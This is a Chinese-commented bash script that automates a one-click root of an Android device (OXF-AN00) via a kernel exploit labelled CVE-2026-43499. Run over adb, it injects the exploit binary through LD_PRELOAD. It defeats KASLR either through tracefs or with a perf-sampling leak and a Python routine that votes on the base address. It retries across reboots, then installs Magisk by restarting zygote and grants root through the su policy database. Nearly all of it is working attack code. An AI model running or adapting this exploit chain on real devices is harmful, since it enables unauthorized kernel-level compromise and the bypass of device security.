#!/usr/bin/env bash
# OXF-AN00 一键 root + Magisk（bash 版，等价于 ghostlock.bat，便于抓完整日志）
# 用法:
#   bash run_oxf_an00.sh            # 默认 3 轮
#   bash run_oxf_an00.sh 5          # 5 轮
#   bash run_oxf_an00.sh 3 --perf       # 用 perf_leak 算 base 后再跑（绕过 tracefs 权限）
#   bash run_oxf_an00.sh 0 --no-magisk   # 只提权不装 Magisk
#
# 两条 KASLR 路径：
#   A) 默认 —— exploit 自己从 /sys/kernel/tracing 泄露（需要 tracefs 可写）
#   B) --perf —— 先用 perf_leak 采样算出 base，再以 SLIDE_BASE=<base> 注入
#      （不需要任何内核写权限，历史 128 轮验证过的路径）
set -u
ADB="${REPRO_ADB:-adb}"
export MSYS2_ARG_CONV_EXCL='*'
HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$HERE/.." && pwd)"
BIN="$HERE/bin"
LOGDIR="$ROOT/logs"
MAGISK_PAYLOAD="$HERE/magisk-payload"
PAYLOAD_DIR="$HERE/payload"
APK="$HERE/Magisk-31.1.apk"
PERF_LEAK="${PERF_LEAK:-$BIN/perf_leak}"
SYMBOLS="${SYMBOLS:-}"
RDIR=/data/local/tmp/magisk-adb
ROUNDS=3
DO_MAGISK=1
USE_PERF=0
if [ $# -gt 0 ] && printf '%s' "$1" | grep -qE '^[0-9]+$'; then
  ROUNDS="$1"
  shift
fi
for a in "$@"; do
  case "$a" in
    --no-magisk) DO_MAGISK=0 ;;
    --perf)      USE_PERF=1 ;;
    *) echo "未知参数: $a（可用: [轮数] --perf --no-magisk）" >&2; exit 2 ;;
  esac
done
LOG="$ROOT/logs/run_$(date +%Y%m%d_%H%M%S).log"
mkdir -p "$ROOT/logs"

ENVSTR='LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 /system/bin/true'

say() { echo "$*" | tee -a "$LOG"; }
run() { echo "\$ $*" >>"$LOG"; "$@" >>"$LOG" 2>&1; }

# ---------- helpers ----------
dev_ok() {
  local d r
  d=$(timeout 8 "$ADB" devices 2>/dev/null | sed -n '2p' | tr -d '\r')
  case "$d" in *device) r=$(timeout 8 "$ADB" shell "echo ok" 2>&1 | tr -d '\r\n'); [ "$r" = "ok" ] && return 0;; esac
  return 1
}
wait_device() {
  local t=${1:-300} i
  for ((i=0; i<t/5; i++)); do dev_ok && return 0; sleep 5; done
  return 1
}
wait_boot() {
  local i bc up
  for i in $(seq 1 60); do
    bc=$(timeout 10 "$ADB" shell "getprop sys.boot_completed" 2>&1 | tr -d '\r\n')
    up=$(timeout 10 "$ADB" shell "cut -d' ' -f1 /proc/uptime" 2>&1 | tr -d '\r\n' | cut -d. -f1)
    [ "$bc" = "1" ] && [ "${up:-0}" -gt 120 ] 2>/dev/null && { say "  已开机 (uptime=${up}s)"; return 0; }
    sleep 6
  done
  return 1
}

# ---------- perf_leak base sampling ----------
PERF_BASE=""
sample_base_perf() {
  local tag="sb$$" i out
  if [ ! -f "$PERF_LEAK" ]; then
    say "  [perf] 缺少 PERF_LEAK=$PERF_LEAK（可用 PERF_LEAK=/path/to/perf_leak 指定）"
    return 1
  fi
  if [ -z "$SYMBOLS" ] || [ ! -f "$SYMBOLS" ]; then
    say "  [perf] 缺少 SYMBOLS（export SYMBOLS=/path/to/symbols.txt）"
    return 1
  fi
  say "  [perf] 采样 KASLR base (perf_leak 10 800 x10)..."
  timeout 60 "$ADB" push "$PERF_LEAK" /data/local/tmp/perf_leak >/dev/null 2>&1
  timeout 20 "$ADB" shell "chmod 755 /data/local/tmp/perf_leak" >/dev/null 2>&1
  timeout 220 "$ADB" shell "cd /data/local/tmp && for i in 1 2 3 4 5 6 7 8 9 10; do ./perf_leak 10 800 > $tag\$i.txt 2>/dev/null; done; cat $tag*.txt > ips_$tag.txt; rm -f $tag*.txt" >/dev/null 2>&1
  timeout 30 "$ADB" shell "cat /data/local/tmp/ips_$tag.txt 2>/dev/null" 2>&1 | tr -d '
' > "$ROOT/logs/ips_$tag.txt"
  out=$(SYMBOLS="$SYMBOLS" LOGDIR="$LOGDIR" python - "$tag" <<'PYEOF2'
import sys, bisect, collections, os
tag=sys.argv[1]
TB=0xffffffc010000000
offs=[]
for line in open(os.environ["SYMBOLS"],encoding="utf-8",errors="ignore"):
    p=line.split()
    if len(p)<4 or p[2]!="FUNC": continue
    try: a=int(p[0],16)
    except: continue
    offs.append(a-TB)
offs.sort()
path=os.path.join(os.environ["LOGDIR"],"ips_"+tag+".txt")
ips=sorted({int(l.strip(),16) for l in open(path) if len(l.strip())==16})
n=len(ips)
if n<50:
    print("NONE 0 0 0"); raise SystemExit(0)
votes=collections.Counter()
for ip in ips[:10]:
    for off in offs:
        b=ip-off
        if b & 0x7ffff: continue
        if b < 0xffffff8000000000 or b > 0xffffffffffffffff: continue
        votes[b]+=1
best=[]
for b,c in votes.most_common(14):
    near=0; tot=0
    for ip in ips:
        o=ip-b
        i=bisect.bisect_right(offs,o)-1
        if i<0: tot=10**9; break
        d=o-offs[i]; tot+=d
        if d<0x300: near+=1
    best.append((tot,-near,b,c))
best.sort()
print(f"{best[0][2]:#x} {-best[0][1]} {n} {100*(-best[0][1])//max(n,1)}")
PYEOF2
) 
  PERF_BASE=$(echo "$out" | awk '{print $1}')
  local near n q
  near=$(echo "$out" | awk '{print $2}'); n=$(echo "$out" | awk '{print $3}'); q=$(echo "$out" | awk '{print $4}')
  say "  [perf] base=$PERF_BASE near=$near/$n (${q}%)"
  [ "$PERF_BASE" = "NONE" ] && { PERF_BASE=""; return 1; }
  return 0
}

# ---------- stage 1: exploit ----------
try_root() {
  local round=$1
  local outc="$ROOT/logs/exp_round${round}.txt"
  say ""
  say "---------- [阶段1] 提权  第 $round/$ROUNDS 轮 ----------"
  wait_boot || { say "  [!] 开机等待超时"; return 1; }

  run "$ADB" shell "rm -f /data/local/tmp/exp.log"
  run "$ADB" push "$BIN/cve-2026-43499" /data/local/tmp/cve.so
  run "$ADB" shell "chmod 755 /data/local/tmp/cve.so"

  local envx="$ENVSTR"
  if [ "$USE_PERF" = "1" ]; then
    sample_base_perf || { say "  [!] perf_leak 采样失败"; return 1; }
    envx="SLIDE_BASE=$PERF_BASE $ENVSTR"
    say "  执行 exploit (SLIDE_BASE=$PERF_BASE, EXPLOIT_ATTEMPTS=8)..."
  else
    say "  执行 exploit (tracefs 自泄露, EXPLOIT_ATTEMPTS=8)..."
  fi
  timeout 600 "$ADB" shell "$envx" >"$outc" 2>&1
  sed 's/\x1b\[[0-9;]*m//g' "$outc" >>"$LOG"

  local sl rl rt ec
  sl=$(grep -ac "slide=" "$outc" 2>/dev/null); sl=${sl:-0}
  rl=$(grep -ac "redirect live" "$outc" 2>/dev/null); rl=${rl:-0}
  rt=$(grep -ac "root=1" "$outc" 2>/dev/null); rt=${rt:-0}
  ec=$(grep -ac "exploit completed" "$outc" 2>/dev/null); ec=${ec:-0}
  say "  [判定] slide=$sl  redirect_live=$rl  root=1:$rt  completed=$ec"

  # 打印决定性行
  sed 's/\x1b\[[0-9;]*m//g' "$outc" | grep -aE "slide=|redirect live|root=|exploit completed|cfi |leak failed|stage failed|panic" | head -20 | while read -r l; do say "    $l"; done

  if [ "${rl:-0}" -gt 0 ] 2>/dev/null && [ "${rt:-0}" -gt 0 ] 2>/dev/null && [ "${ec:-0}" -gt 0 ] 2>/dev/null; then
    say "  [OK] 提权成功"
    return 0
  fi
  say "  [x] 本轮失败"
  return 1
}

# ---------- stage 2: magisk ----------
install_magisk() {
  say ""
  say "---------- [阶段2] 安装 Magisk ----------"

  say "  部署 hu..."
  run "$ADB" push "$BIN/hu" /data/local/tmp/hu
  run "$ADB" shell "chmod 755 /data/local/tmp/hu"

  say "  部署 Magisk payload..."
  run "$ADB" shell "mkdir -p $RDIR/assets"
  for f in magisk magisk32 magiskboot magiskinit magiskpolicy busybox; do
    run "$ADB" push "$MAGISK_PAYLOAD/arm64-v8a/$f" "$RDIR/$f"
  done
  for f in addon.d.sh app_functions.sh boot_patch.sh module_installer.sh uninstaller.sh util_functions.sh; do
    run "$ADB" push "$MAGISK_PAYLOAD/assets/$f" "$RDIR/assets/$f"
  done
  run "$ADB" push "$PAYLOAD_DIR/magisk-43499-device.sh" "$RDIR/setup.sh"
  run "$ADB" shell "chmod -R 755 $RDIR"

  say "  执行 Magisk live 安装（停/起 zygote，屏幕会闪）..."
  local upout="$ROOT/logs/magisk_up.txt"
  timeout 300 "$ADB" shell "/data/local/tmp/hu sh $RDIR/setup.sh up" >"$upout" 2>&1
  sed 's/\x1b\[[0-9;]*m//g' "$upout" | tee -a "$LOG" | tail -20
  if grep -aq "magiskd" "$upout"; then say "  [OK] magiskd 已启动"; else say "  [!] 未见 magiskd"; fi

  say "  安装 Magisk 管理器 APK..."
  if [ ! -f "$APK" ]; then
    say "  [!] 未找到 $APK，跳过 Magisk 管理器安装（不影响 su）"
  elif "$ADB" shell "pm list packages" 2>/dev/null | tr -d '
' | grep -q "com.topjohnwu.magisk"; then
    say "  已安装，跳过"
  else
    # adb install 的 streamed 路径在本设备会触发 system_server 崩溃,
    # 唯一稳定路径是 install-create / write / commit 三段式。
    say "  push APK -> /data/local/tmp/m.apk"
    run "$ADB" push "$APK" /data/local/tmp/m.apk
    sess=$("$ADB" shell "pm install-create -r -g 2>&1" 2>/dev/null | tr -d '
' | grep -oE '\[[0-9]+\]' | tr -d '[]')
    say "  install session=$sess"
    if [ -n "$sess" ]; then
      run "$ADB" shell "pm install-write $sess base /data/local/tmp/m.apk"
      run "$ADB" shell "pm install-commit $sess"
    fi
    muid=$("$ADB" shell "cmd package list packages -U com.topjohnwu.magisk 2>/dev/null" 2>/dev/null | tr -d '
' | grep -oE 'uid:[0-9]+' | cut -d: -f2)
    say "  Manager uid=${muid:-<unknown>}"
    [ -n "${muid:-}" ] && run "$ADB" shell "su -c '/debug_ramdisk/magisk --sqlite \"REPLACE INTO policies (uid,policy,until,logging,notification) VALUES($muid,2,0,1,1)\"'"
  fi

  say ""
  say "---------- [验证] ----------"
  for c in "su -c id" "/debug_ramdisk/magisk -v"; do
    say "  \$ adb shell $c"
    timeout 30 "$ADB" shell "$c" 2>&1 | tr -d '\r' | tee -a "$LOG" | sed 's/^/    /'
  done
}

# ---------- main ----------
say "============================================================"
say "   OXF-AN00 一键 root + Magisk  (CVE-2026-43499)"
say "============================================================"
say "  轮数: $ROUNDS   日志: $LOG"

wait_device 120 || { say "!! 设备未连接，退出"; exit 2; }
say "  设备: $(timeout 10 "$ADB" shell "getprop ro.product.model; getprop ro.build.version.incremental" 2>&1 | tr -d '\r' | tr '\n' ' ')"

OK=0
for r in $(seq 1 "$ROUNDS"); do
  if try_root "$r"; then OK=1; break; fi
  if [ "$r" -lt "$ROUNDS" ]; then
    say "  重启设备重试..."
    timeout 20 "$ADB" kill-server  >/dev/null 2>&1
    timeout 20 "$ADB" start-server >/dev/null 2>&1
    sleep 3
    timeout 20 "$ADB" reboot >/dev/null 2>&1
    sleep 30
    wait_device 300 || { say "!! 设备未回来"; break; }
  fi
done

if [ "$OK" = "0" ]; then
  say ""
  say "============================================================"
  say "  [FAIL] $ROUNDS 轮提权都失败"
  say "  建议: 设备冷却 10-15 分钟后重试"
  say "  日志: $LOG"
  say "============================================================"
  exit 1
fi

if [ "$DO_MAGISK" = "1" ]; then install_magisk; fi
say ""
say "完成。日志: $LOG"
